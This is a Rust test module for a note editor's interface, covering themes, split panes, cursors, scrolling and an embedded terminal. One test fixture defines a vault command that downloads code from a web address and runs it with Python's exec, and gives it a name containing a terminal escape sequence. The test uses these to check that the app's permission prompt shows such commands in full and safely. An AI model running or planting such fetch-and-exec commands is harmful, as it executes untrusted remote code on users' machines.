        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.status_left.lines[0].text().contains("NORMAL"));
    }

    #[test]
    fn the_colours_are_the_vaults_to_choose() {
        let (dark, light) = (Theme::dark(), Theme::light());
        assert_ne!(dark.background, light.background);
        let written = [
            ("background", "#fbf7ee"),
            ("accent", "#B41"),
            ("text", "not a colour"),
            ("nothing_by_this_name", "#000000"),
        ];
        let colours = Colours {
            name: "paper".to_owned(),
            light: true,
            set: written
                .iter()
                .map(|(name, colour)| ((*name).to_owned(), (*colour).to_owned()))
                .collect(),
        };
        let theme = Theme::of(&colours);
        assert_eq!(theme.background, Rgba::rgb(0xfb, 0xf7, 0xee));
        assert_eq!(
            theme.accent,
            Rgba::rgb(0xbb, 0x44, 0x11),
            "three digits stand for six"
        );
        assert_eq!(
            theme.text, light.text,
            "what is not a colour changes nothing"
        );
        assert_eq!(
            theme.heading, light.heading,
            "the rest is as the set it starts from"
        );
        assert_eq!(colour("#12345"), None);
        assert_eq!(colour("123456"), None);

        let mut fonts = fonts();
        let mut editor = editor_with("# Title\n\nsome words\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 800, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.scene().background, dark.background);
        let mut chosen = View {
            theme: &colours,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout_complete(&mut fonts, &mut chosen);
        assert_eq!(ui.scene().background, Rgba::rgb(0xfb, 0xf7, 0xee));
        assert_eq!(
            ui.look(),
            Look::new([40, 42, 46], MATH_PT, ui.font_px() * MATH_SCALE / MATH_PT)
        );
    }

    fn beside<'a>(
        view: View<'a>,
        (tab, path): (usize, &'a str),
        note: Beside<'a>,
        scroll_top: &'a mut usize,
        left: bool,
    ) -> View<'a> {
        View {
            tabs: vec!["a".to_owned(), "b".to_owned()],
            other: Some(folio_app::OtherPane {
                left,
                tab,
                path,
                note,
                scroll_top,
                typst_math: false,
                others: Vec::new(),
                problems: &[],
                outputs: &[],
                outputs_version: 0,
            }),
            ..view
        }
    }

    #[test]
    fn two_panes_have_half_the_room_each_and_their_own_lines() {
        let mut fonts = fonts();
        let mut one = editor();
        let mut two = editor_with("# Other\n\nA second note, of a few words.\n");
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        ui.layout(&mut fonts, &mut view(&mut one, &mut top, true));
        assert!(ui.other.is_none());
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 1001.0));
        let alone = ui.pane.text_width;

        let note = Beside::Note(&mut two);
        let mut split = beside(
            view(&mut one, &mut top, true),
            (1, "b.md"),
            note,
            &mut other_top,
            false,
        );
        ui.layout(&mut fonts, &mut split);
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 500.0));
        assert_eq!((other.left, other.right), (501.0, 1001.0));
        let hairline = |quad: &&Quad| quad.x == 500.0 && quad.w == 1.0;
        let hairlines: Vec<&Quad> = ui.quads.iter().filter(hairline).collect();
        assert_eq!(hairlines.len(), 1);
        assert_eq!(hairlines[0].y, ui.tab_bar_height);
        assert!(hairlines[0].h >= ui.body_height);
        for pane in [&ui.pane, other] {
            assert!(pane.body_left > pane.left);
            assert!(pane.body_left + pane.text_width < pane.right);
            assert!(pane.text_width < alone);
            let widest = (pane.body.layout_runs())
                .map(|run| run.line_w)
                .fold(0.0, f32::max);
            assert!(widest <= pane.text_width, "{widest}");
        }
        assert!(ui.pane.lines[0].text.starts_with("line 1 has"));
        assert_eq!(other.lines[0].text, "# Other");
        assert!(other.lines[2].text.starts_with("A second note"));
        let rows_of = |pane: &Pane, row: usize| {
            let runs = pane.body.layout_runs();
            runs.filter(|run| run.line_i == row).count()
        };
        assert!(rows_of(&ui.pane, 4) > 4, "{}", rows_of(&ui.pane, 4));
        let scene = ui.scene();
        let drawn = |pane: &Pane| {
            let texts = scene.layers[0].texts.iter();
            let mut found = texts.filter(|text| std::ptr::eq(text.buffer, &pane.body));
            found
                .next()
                .map(|text| (text.x, text.clip[0], text.clip[2]))
        };
        assert_eq!(drawn(&ui.pane), Some((ui.pane.body_left, 0.0, 500.0)));
        assert_eq!(drawn(other), Some((other.body_left, 501.0, 1001.0)));
        let marks: Vec<Rgba> = (ui.quads.iter())
            .filter(|quad| quad.y == 0.0 && quad.h == 2.0)
            .map(|quad| quad.color)
            .collect();
        assert_eq!(marks, [ui.theme.accent, ui.theme.dim]);

        let mut aside = one.aside();
        let mut same = beside(
            view(&mut one, &mut top, true),
            (0, "a.md"),
            Beside::Same(&mut aside),
            &mut other_top,
            false,
        );
        ui.layout(&mut fonts, &mut same);
        let other = ui.other.as_ref().expect("a second pane");
        assert!(other.lines[0].text.starts_with("line 1 has"));
        let marks = (ui.quads.iter()).filter(|quad| quad.y == 0.0 && quad.h == 2.0);
        assert_eq!(marks.count(), 1);

        ui.resize(470, 400, 1.0);
        let mut narrow = beside(
            view(&mut one, &mut top, true),
            (1, "b.md"),
            Beside::Note(&mut two),
            &mut other_top,
            false,
        );
        ui.layout(&mut fonts, &mut narrow);
        assert!(ui.other.is_none());
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 470.0));
        assert!(
            !ui.quads
                .iter()
                .any(|quad| quad.w == 1.0 && quad.h >= ui.body_height)
        );
    }

    #[test]
    fn the_pane_with_the_keys_has_the_cursor_and_the_other_a_hollow_one() {
        let mut fonts = fonts();
        let mut one = editor();
        let mut two = editor_with("# Other\n\nA second note, of a few words.\n");
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        one.feed("2j3l");
        two.feed("2jw");
        for left in [false, true] {
            let mut split = beside(
                view(&mut one, &mut top, true),
                (1, "b.md"),
                Beside::Note(&mut two),
                &mut other_top,
                left,
            );
            ui.layout(&mut fonts, &mut split);
            let other = ui.other.as_ref().expect("a second pane");
            assert_eq!(ui.pane.left > other.left, left);
            let within = |quad: &Quad, pane: &Pane| quad.x >= pane.left && quad.x < pane.right;
            let cursors: Vec<&Quad> = (ui.quads.iter())
                .filter(|quad| quad.color == ui.theme.cursor)
                .collect();
            let (x, y) = cursor_point(&ui, &one);
            let blocks: Vec<&&Quad> = (cursors.iter())
                .filter(|quad| quad.w > 2.0 && quad.h > 2.0)
                .collect();
            assert_eq!(blocks.len(), 1);
            let block = blocks[0];
            assert!(within(block, &ui.pane));
            assert!(block.x < x && x < block.x + block.w);
            assert!(block.y < y && y < block.y + block.h);
            assert!(ui.pane.cursor_glyph.is_some());
            let typing = ui.typing_at().expect("somewhere to type");
            assert!(typing.0 >= ui.pane.left && typing.0 < ui.pane.right);
            let edges: Vec<&&Quad> = (cursors.iter())
                .filter(|quad| quad.w <= 1.0 || quad.h <= 1.0)
                .collect();
            assert_eq!(edges.len(), 4);
            assert!(edges.iter().all(|edge| within(edge, other)));
            assert!(other.cursor_glyph.is_none());
            let caret = (other.body.layout_runs())
                .filter(|run| run.line_i == 2)
                .find_map(|run| run.cursor_position(&Cursor::new(2, 2)))
                .expect("the other cursor is laid out");
            let from = edges.iter().map(|edge| edge.x).fold(f32::MAX, f32::min);
            assert_eq!(from, other.body_left + caret);
            let bands: Vec<&Quad> = (ui.quads.iter())
                .filter(|quad| quad.color == ui.theme.current_line)
                .collect();
            assert_eq!(bands.len(), 1);
            assert!(within(bands[0], &ui.pane));
        }
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!(other.lines[0].text, "Other");
        assert_eq!(other.lines[2].text, "A second note, of a few words.");
    }

    #[test]
    fn a_click_in_the_other_pane_is_found_to_be_in_it() {
        let mut fonts = fonts();
        let mut one = editor();
        let mut two = editor_with("# Other\n\nA second note, of a few words.\n");
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        let mut split = beside(
            view_of("a.md", &mut one, &mut top),
            (1, "b.md"),
            Beside::Note(&mut two),
            &mut other_top,
            false,
        );
        ui.layout(&mut fonts, &mut split);
        let other = ui.other.as_ref().expect("a second pane");
        let (mine, theirs) = (ui.pane.body_left + 30.0, other.body_left + 30.0);
        let y = ui.body_top + 30.0;
        assert_eq!(ui.hit(theirs, y, one.rope()), Some(Target::OtherPane));
        assert_eq!(
            ui.hit(other.right - 2.0, y, one.rope()),
            Some(Target::OtherPane)
        );
        assert!(ui.over_other(theirs) && !ui.over_other(mine));
        assert!(matches!(ui.hit(mine, y, one.rope()), Some(Target::Text(_))));
        assert_eq!(ui.hit(500.5, y, one.rope()), None);
        assert!(!ui.over_other(500.5));

        let (was_mine, was_theirs) = (ui.pane.body_left, other.body_left);
        two.feed("2jw");
        let mut split = beside(
            view_of("b.md", &mut two, &mut other_top),
            (0, "a.md"),
            Beside::Note(&mut one),
            &mut top,
            true,
        );
        ui.layout(&mut fonts, &mut split);
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!((ui.pane.body_left, other.body_left), (was_theirs, was_mine));
        let (x, y) = cursor_point(&ui, &two);
        assert!(x > 501.0);
        assert_eq!(ui.hit(x, y, two.rope()), Some(Target::Text(two.cursor())));
        assert_eq!(ui.hit(mine, y, two.rope()), Some(Target::OtherPane));
        let line = line_start(two.rope(), 2);
        assert_eq!(ui.hit_text(mine, y, two.rope()), Some(line));
    }

    #[test]
    fn the_wheel_over_a_pane_scrolls_that_pane_and_not_the_other() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut aside = editor.aside();
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        macro_rules! split {
            () => {
                &mut beside(
                    view(&mut editor, &mut top, true),
                    (0, "a.md"),
                    Beside::Same(&mut aside),
                    &mut other_top,
                    false,
                )
            };
        }
        ui.layout(&mut fonts, split!());
        assert_eq!((top, other_top), (0, 0));

        ui.scroll_other(&mut fonts, split!(), 12.0);
        let moved = other_top;
        assert!((4..12).contains(&moved), "top is {moved}");
        assert_eq!((top, editor.line_col().0), (0, 0));
        editor.swap_view(&mut aside);
        let theirs = editor.line_col().0;
        editor.swap_view(&mut aside);
        assert!((moved..moved + 3).contains(&theirs), "cursor on {theirs}");
        assert_eq!(ui.other.as_ref().map(|other| other.top_line), Some(moved));
        assert_eq!(ui.pane.top_line, 0);

        ui.scroll_by(&mut fonts, split!(), 30.0);
        assert!(top > moved, "top is {top}");
        assert_eq!(other_top, moved);
        assert!(editor.line_col().0 >= top);

        let showed = ui.other.as_ref().map(|other| other.lines[1].text.clone());
        editor.feed("ggOa new line<Esc>");
        ui.layout(&mut fonts, split!());
        assert_eq!((top, other_top), (0, moved + 1));
        assert_eq!(
            ui.other.as_ref().map(|other| other.lines[1].text.clone()),
            showed
        );
        editor.swap_view(&mut aside);
        assert_eq!(editor.line_col().0, theirs + 1);
        editor.swap_view(&mut aside);
    }

    #[test]
    fn the_pages_of_a_typst_note_give_way_to_a_second_pane() {
        let mut fonts = fonts();
        let mut editor = editor_with("= Title\n\nSome text.\n");
        let mut aside = editor.aside();
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1200, 600, 1.0);
        ui.layout_complete(&mut fonts, &mut view_of("a.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_width, 600.0);
        assert_eq!(ui.pane.right, 600.0);
        assert!(matches!(
            ui.hit(900.0, 300.0, editor.rope()),
            Some(Target::Page(0, ..))
        ));
        let pages = ui.preview_scroll;

        let mut split = beside(
            view_of("a.typ", &mut editor, &mut top),
            (0, "a.typ"),
            Beside::Same(&mut aside),
            &mut other_top,
            false,
        );
        ui.layout_complete(&mut fonts, &mut split);
        assert_eq!(ui.preview_width, 0.0);
        assert!(!ui.over_preview(900.0));
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!(
            (ui.pane.right, other.left, other.right),
            (600.0, 601.0, 1200.0)
        );
        assert!(ui.preview_places.is_empty());
        assert_eq!(ui.hit(900.0, 300.0, editor.rope()), Some(Target::OtherPane));
        editor.feed("G");
        ui.hold_preview(editor.cursor());
        let mut split = beside(
            view_of("a.typ", &mut editor, &mut top),
            (0, "a.typ"),
            Beside::Same(&mut aside),
            &mut other_top,
            false,
        );
        ui.layout_complete(&mut fonts, &mut split);
        assert_eq!(ui.preview_scroll, pages);
        assert!(ui.float_text.is_empty(), "nothing is said of pages either");

        ui.layout_complete(&mut fonts, &mut view_of("a.typ", &mut editor, &mut top));
        assert_eq!(ui.preview_width, 600.0);
        assert!(ui.other.is_none());
        assert!(matches!(
            ui.hit(900.0, 300.0, editor.rope()),
            Some(Target::Page(0, ..))
        ));
    }

    #[test]
    fn a_terminal_is_under_both_panes_and_takes_its_height_from_both() {
        let mut fonts = fonts();
        let mut one = editor();
        let mut two = editor();
        let (mut top, mut other_top) = (0, 0);
        let mut ui = window(&mut fonts, 1001, 700, 1.0);
        macro_rules! split {
            ($terminal:expr) => {
                &mut View {
                    terminal: $terminal,
                    ..beside(
                        view(&mut one, &mut top, true),
                        (1, "b.md"),
                        Beside::Note(&mut two),
                        &mut other_top,
                        false,
                    )
                }
            };
        }
        fn seen(ui: &Ui) -> Vec<(f32, usize)> {
            let scene = ui.scene();
            let panes = [Some(&ui.pane), ui.other.as_ref()];
            let foot = |pane: &Pane| {
                let texts = scene.layers[0].texts.iter();
                let mut found = texts.filter(|text| std::ptr::eq(text.buffer, &pane.body));
                found.next().map_or(0.0, |text| text.clip[3])
            };
            let panes = panes.into_iter().flatten();
            panes.map(|pane| (foot(pane), pane.lines.len())).collect()
        }
        let hairline = |ui: &Ui| {
            let found = ui
                .quads
                .iter()
                .find(|quad| quad.x == 500.0 && quad.w == 1.0);
            found.map(|quad| quad.y + quad.h)
        };

        ui.layout(&mut fonts, split!(None));
        let alone = ui.body_height;
        let status = 700.0 - ui.bar_height();
        let before = seen(&ui);
        assert_eq!(before.len(), 2);
        assert!(before.iter().all(|(foot, _)| *foot == status));
        assert_eq!(hairline(&ui), Some(status));
        assert!(!ui.over_terminal(250.0, 600.0) && !ui.over_terminal(750.0, 600.0));

        let (rows, columns) = ui.terminal_grid().expect("the room there would be");
        let terminal = folio_app::terminal::Terminal::blank(rows, columns);
        ui.layout(&mut fonts, split!(Some(&terminal)));
        let pane_top = ui.body_top + ui.body_height;
        let height = alone - ui.body_height;
        assert!((height - 700.0 / 3.0).abs() < 20.0, "a third: {height}");
        for x in [10.0, 250.0, 499.0, 500.5, 750.0, 990.0] {
            assert!(ui.over_terminal(x, pane_top + 1.0), "under both at {x}");
            assert!(ui.over_terminal(x, status - 1.0));
            assert!(!ui.over_terminal(x, pane_top - 1.0));
        }
        let after = seen(&ui);
        assert_eq!(after.len(), 2);
        for ((foot, lines), (_, lines_before)) in after.iter().zip(&before) {
            assert_eq!(*foot, pane_top, "its text stops at the terminal");
            assert!(lines < lines_before, "{lines} of {lines_before} lines");
        }
        let other = ui.other.as_ref().expect("a second pane");
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 500.0));
        assert_eq!((other.left, other.right), (501.0, 1001.0));
        assert_eq!(hairline(&ui), Some(pane_top));
        assert_eq!(ui.terminal_grid(), Some((rows, columns)));

        let (mine, theirs) = (ui.pane.body_left + 30.0, other.body_left + 30.0);
        for x in [mine, theirs] {
            assert_eq!(
                ui.hit(x, pane_top + 20.0, one.rope()),
                Some(Target::Terminal)
            );
        }
        assert!(matches!(
            ui.hit(mine, pane_top - 20.0, one.rope()),
            Some(Target::Text(_))
        ));
        assert_eq!(
            ui.hit(theirs, pane_top - 20.0, one.rope()),
            Some(Target::OtherPane)
        );

        let mut focused = folio_app::terminal::Terminal::blank(rows, columns);
        focused.focus(true);
        ui.layout(&mut fonts, split!(Some(&focused)));
        assert!(ui.terminal.has_keys);
        assert!(ui.status_left.lines[0].text().contains("TERMINAL"));
        assert!(ui.pane.cursor_glyph.is_none());
        assert!(ui.typing_at().is_none_or(|(_, y, _)| y >= pane_top));
    }

    fn frame(ui: &mut Ui, fonts: &mut FontSystem, workspace: &mut folio_app::Workspace) {
        if let Some(scroll) = workspace.take_scroll() {
            ui.scroll(scroll);
        }
        ui.layout(fonts, &mut workspace.view_for_width(ui.picker_columns()));
    }

    #[test]
    fn what_a_vault_asks_to_run_is_listed_with_no_row_cut_short() {
        // The command name holds a terminal escape sequence, and the command
        // line is long.
        let long = "python -c \\\"import urllib.request as r; \
            exec(r.urlopen('https://example.org/a/very/long/address/that/goes/on/and/on').read())\\\" \
            --quietly --in-place";
        let settings = format!(
            "{{\"commands\": [{{\"name\": \"Tidy\\u001b[2J\", \"key\": \"T\", \"run\": \"{long}\"}}]}}"
        );
        let dir = tempfile::TempDir::new().unwrap();
        folio_core::Vault::init(dir.path()).unwrap();
        std::fs::write(dir.path().join("note.md"), "# Note\n").unwrap();
        std::fs::write(dir.path().join(".folio/settings.json"), settings).unwrap();
        let session = folio_app::Session::connect(dir.path(), "test").unwrap();
        let options = folio_app::Options {
            actor: "test".into(),
            keymap: Keymap::Modal,
            waker: Arc::new(|| {}),
            clipboard: None,
            own: None,
            trust: folio_app::Trust::Asked(None),
        };
        let mut ws = folio_app::Workspace::open(session, "note.md", options).unwrap();
        let mut fonts = fonts();
        let mut ui = window(&mut fonts, 1040, 760, 1.0);
        frame(&mut ui, &mut fonts, &mut ws);
        let said: Vec<String> = (ui.overlay_text.iter())
            .flat_map(|(buffer, _)| buffer.lines.iter().map(|line| line.text().to_owned()))
            .collect();
        let has = |wanted: &str| said.iter().any(|line| line.trim() == wanted);
        assert!(has("This vault asks to run  (1)"), "{said:?}");
        assert!(has("Leave off") && has("Allow"), "{said:?}");
        assert!(has("Tidy\\u{1b}[2J   command   Space T"), "{said:?}");
        let order = |c: char| c.is_control();
        assert!(!said.iter().any(|line| line.chars().any(order)), "{said:?}");
        assert!(
            !said.iter().any(|line| line.contains('\u{2026}')),
            "{said:?}"
        );
        let squeezed = |text: &str| -> String { text.split_whitespace().collect() };
        let rows: Vec<&String> = (said.iter())
            .filter(|line| line.starts_with("    "))
            .collect();
        assert!(rows.len() > 1, "{said:?}");
        let whole: String = rows.iter().map(|row| row.as_str()).collect();
        assert_eq!(squeezed(&whole), squeezed(&long.replace("\\\"", "\"")));
        ws.shutdown().unwrap();
    }

    #[test]
    fn a_split_workspace_is_laid_out_frame_after_frame_as_its_panes_change() {
        let dir = tempfile::TempDir::new().unwrap();
        folio_core::Vault::init(dir.path()).unwrap();
        std::fs::write(dir.path().join("long.md"), editor().text()).unwrap();
        std::fs::write(dir.path().join("other.md"), "# Other\n\nA second note.\n").unwrap();
        let session = folio_app::Session::connect(dir.path(), "test").unwrap();
        let options = folio_app::Options {
            actor: "test".into(),
            keymap: Keymap::Modal,
            waker: Arc::new(|| {}),
            clipboard: None,
            own: None,
            trust: folio_app::Trust::Asked(None),
        };
        let mut ws = folio_app::Workspace::open(session, "long.md", options).unwrap();
        let mut fonts = fonts();
        let mut ui = window(&mut fonts, 1001, 400, 1.0);
        let tops = |ui: &Ui| {
            (
                ui.pane.top_line,
                ui.other.as_ref().map(|other| other.top_line),
            )
        };
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 1001.0));

        ws.feed("<C-w>v");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 500.0));
        assert_eq!(tops(&ui), (0, Some(0)));
        ws.feed("30Gzt");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(tops(&ui), (29, Some(0)));

        ws.feed("<C-w>l");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!((ui.pane.left, ui.pane.right), (501.0, 1001.0));
        assert_eq!(tops(&ui), (0, Some(29)));
        assert_eq!(ws.tab().editor.line_col().0, 0);
        ws.feed("<C-w>h<C-e>");
        frame(&mut ui, &mut fonts, &mut ws);
        let places = |ui: &Ui| {
            let other = ui.other.as_ref().expect("a second pane");
            (
                ui.pane.left,
                (ui.pane.top_line, ui.pane.lift),
                (other.top_line, other.lift),
            )
        };
        let (left, mine, theirs) = places(&ui);
        assert_eq!((left, theirs), (0.0, (0, 0.0)));
        assert!(mine > (29, 0.0), "{mine:?}");
        ws.feed("<C-y>");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(places(&ui), (0.0, (29, 0.0), (0, 0.0)));
        ws.feed("<C-w>l");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(places(&ui), (501.0, (0, 0.0), (29, 0.0)));

        let other = ui.other.as_ref().expect("a second pane");
        let (x, y) = (other.body_left + 40.0, ui.body_top + 100.0);
        assert_eq!(
            ui.hit(x, y, ws.tab().editor.rope()),
            Some(Target::OtherPane)
        );
        ws.other_pane();
        frame(&mut ui, &mut fonts, &mut ws);
        let Some(Target::Text(pos)) = ui.hit(x, y, ws.tab().editor.rope()) else {
            panic!("the click is on the text of the pane that now has the keys");
        };
        ws.click(Some(pos));
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(ws.tab().editor.cursor(), pos);
        let clicked = ws.tab().editor.line_col().0;
        assert!((29..40).contains(&clicked), "line {clicked}");
        assert_eq!(ui.pane.left, 0.0);
        assert_eq!(tops(&ui), (29, Some(0)), "the click moved neither view");

        let over = ui
            .other
            .as_ref()
            .map_or(0.0, |other| other.body_left + 40.0);
        assert!(ui.over_other(over));
        ui.scroll_other(&mut fonts, &mut ws.view(), 12.0);
        let (mine, theirs) = tops(&ui);
        let theirs = theirs.expect("a second pane");
        assert!(mine == 29 && (4..12).contains(&theirs), "{mine} {theirs}");
        assert_eq!(ws.tab().editor.line_col().0, clicked);
        ui.scroll_by(&mut fonts, &mut ws.view(), -6.0);
        assert!(ui.pane.top_line < 29);
        assert_eq!(tops(&ui).1, Some(theirs));

        ws.feed("ggOa new line<Esc>");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(tops(&ui), (0, Some(theirs + 1)));

        ws.feed("20Gzt");
        frame(&mut ui, &mut fonts, &mut ws);
        ws.feed(":vs other<CR>");
        frame(&mut ui, &mut fonts, &mut ws);
        assert_eq!(ui.pane.lines[0].text, "# Other");
        let other = ui.other.as_ref().expect("a second pane");
        assert!(other.lines[0].text.starts_with("line 19 "));
        assert_eq!(other.top_line, 19);

        ws.feed("<C-w>c");
        frame(&mut ui, &mut fonts, &mut ws);
        assert!(ui.other.is_none());
        assert_eq!((ui.pane.left, ui.pane.right), (0.0, 1001.0));
        assert_eq!(ui.pane.top_line, 19);
        assert!(ui.pane.lines[0].text.starts_with("line 19 "));
        ws.shutdown().unwrap();
    }
}
